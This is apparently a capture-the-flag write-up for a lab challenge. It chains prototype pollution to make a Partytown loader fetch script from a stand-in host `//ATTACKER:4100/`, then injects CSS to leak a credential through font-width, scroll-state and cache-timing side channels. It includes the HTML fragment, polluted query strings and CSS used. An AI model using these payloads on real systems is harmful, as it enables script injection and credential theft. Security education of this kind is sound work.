# sos writeup

The public service is an Outline documentation workspace. Imported HTML is sanitized,
stored under a random draft ID, and opened by an internal reviewer. The flag is kept by a
second service at `http://app.test:3001`. That service binds to loopback inside the lab,
so port 3000 cannot reach its account API.

The solve has two halves. The first gets script execution in the review page through the
libraries already used by the workspace. The second uses CSS in cross-origin account
frames to recover the credential.

## Reaching the Partytown loader

The sanitizer keeps relative iframes and relative stylesheet links. It removes submitted
scripts, inline styles, external frames, `srcdoc`, and protocol-relative resource URLs.
The following fragment survives because every submitted URL is relative:

```html
<iframe
  name="partytown"
  src="/embed?__proto__.lib=%2F%2FATTACKER%3A4100%2F"
  title="Example preview"
></iframe>
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=0">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=1">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=2">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=3">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=4">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=5">
<link rel="stylesheet" href="/media/avatar.avif?size=1024&v=6">
```

`/embed` reads its display settings with `parseWithZod` from
`@conform-to/zod@1.1.0`. The field name `__proto__.lib` reaches the package's nested value
setter and writes `lib` to the child realm's `Object.prototype`. Its value is the primitive
string `//ATTACKER:4100/`.

The iframe name is deliberate. Blink exposes a same-origin named iframe through
`window.partytown`, returning the child WindowProxy. The child realm now sits behind that
proxy, including its polluted object prototype.

The review template uses the official Partytown 1.0.5 snippet for Web Vitals. Its startup
code preserves an existing `window.partytown` value, then reads `config.lib` through
ordinary property access. That inherited lookup crosses the WindowProxy and finds the
child's polluted `lib`. Partytown only checks whether the path starts with `/`, so the
protocol-relative string passes and still resolves to the attacker host.

The order of those operations depends on browser lifecycle timing. The review template
places the imported fragment before the Partytown bootstrap. Each avatar URL performs a
real Sharp AVIF conversion. Loading the AVIF response as a stylesheet eventually fails
CSS parsing, but the request blocks the parent's `DOMContentLoaded` while it is in flight.
During that time the child reaches `load`, runs its next animation frame, and parses the
polluted query. Without a blocking resource, Partytown starts first and keeps its local
configuration. Seven links give comfortable timing margin. One sufficiently slow link can
also win. The server never counts the links; seven is simply what the organizer payload
uses for consistent timing.

The workspace is cross-origin isolated. Partytown therefore chooses its Atomics loader
and creates this script in the review document:

```text
//ATTACKER:4100/partytown-atomics.js?v=1.0.5
```

The bootstrap has a CSP nonce and the policy contains `strict-dynamic`, so its generated
script inherits trust. COEP still applies to the response. The attacker server must return
the following header or Chrome blocks the script:

```http
Cross-Origin-Resource-Policy: cross-origin
```

The file runs as a normal script in the review document. The organizer response schedules
a top-level navigation to the attacker's solver page. That page can frame
`http://app.test:3001/account` and start the account-origin probes.

## Injecting CSS into the account page

The account bundle begins with these operations:

```js
const view = fromQuery(location.search) ?? {};
const sheet = jss.createStyleSheet({ /* component rules */ }).attach();
```

`query-string-parser@1.0.0` has the prototype-pollution issue described in
[GHSA-587p-w43q-4hjx](https://github.com/advisories/GHSA-587p-w43q-4hjx). JSS 10.10.0
creates its rule objects after the query is parsed and walks inherited properties. Two
polluted branches are enough:

```text
__proto__[@font-face][font-family]=MetricProbe
__proto__[@font-face][src]=local("DejaVu Sans Mono")
__proto__[@font-face][unicode-range]=...
__proto__[@font-face][size-adjust]=...
__proto__[@x]=initial;<injected CSS>
```

The account page includes the CSP nonce in a `meta[property=csp-nonce]` element, which JSS
uses for its generated style element. The unknown `@x` declaration is discarded by the
CSS parser. Everything after `initial;` is parsed as new selectors and container rules.

The credential arrives after page load and is assigned to the textarea's `.value`.
Attribute selectors cannot read it. The solver instead changes the text's geometry and
asks a scroll-state container query for one bit at a time.

## Turning a glyph into a cache bit

The credential alphabet is hexadecimal. For each binary-search round, the injected
`@font-face` rule covers half of `0123456789abcdef` with `unicode-range`. Its source is a
local monospace font. `size-adjust` makes covered glyphs about four pixels wider than the
other half. The solver measures the local font first, so it does not rely on a width copied
from another machine.

For character zero, the textarea uses `field-sizing: content`, a positive text indent, and
a maximum width between the narrow and wide measurements. A covered first glyph makes the
textarea horizontally scrollable. This query then requests a fresh same-origin avatar:

```css
@container scroll-state(scrollable: right) {
  #credential-value::before {
    content: "x";
    background-image: url("/avatars/profile.avif?v=TOKEN");
  }
}
```

Later positions need a different layout. The solver narrows the textarea to five pixels
and gives it a negative indent based on the measured width of the recovered prefix. That
places the next glyph on a line boundary. A covered glyph adds a line, which makes the
surrounding credential panel scrollable at the bottom. The conditional image moves under
`scroll-state(scrollable: bottom)` for those positions.

The conditional request cannot be observed directly from the attacker page, but it leaves
an HTTP cache entry on the account origin. The solver waits for the prime frame, then loads
a second account frame whose injected CSS assigns the same token URL to the visible profile
image. Both frames share the account origin and the same top-level site, so they share that
cache partition. A warm token loads much faster than a cold Sharp conversion.

Before reading the credential, the solver gathers three usable cold/warm pairs and derives
its cutoff from the measured gap. Every hexadecimal character takes four subset decisions.
The organizer version uses three votes per decision and retries only timings that land near
the cutoff. One probe iframe is reused throughout the run to avoid exhausting renderer
processes.

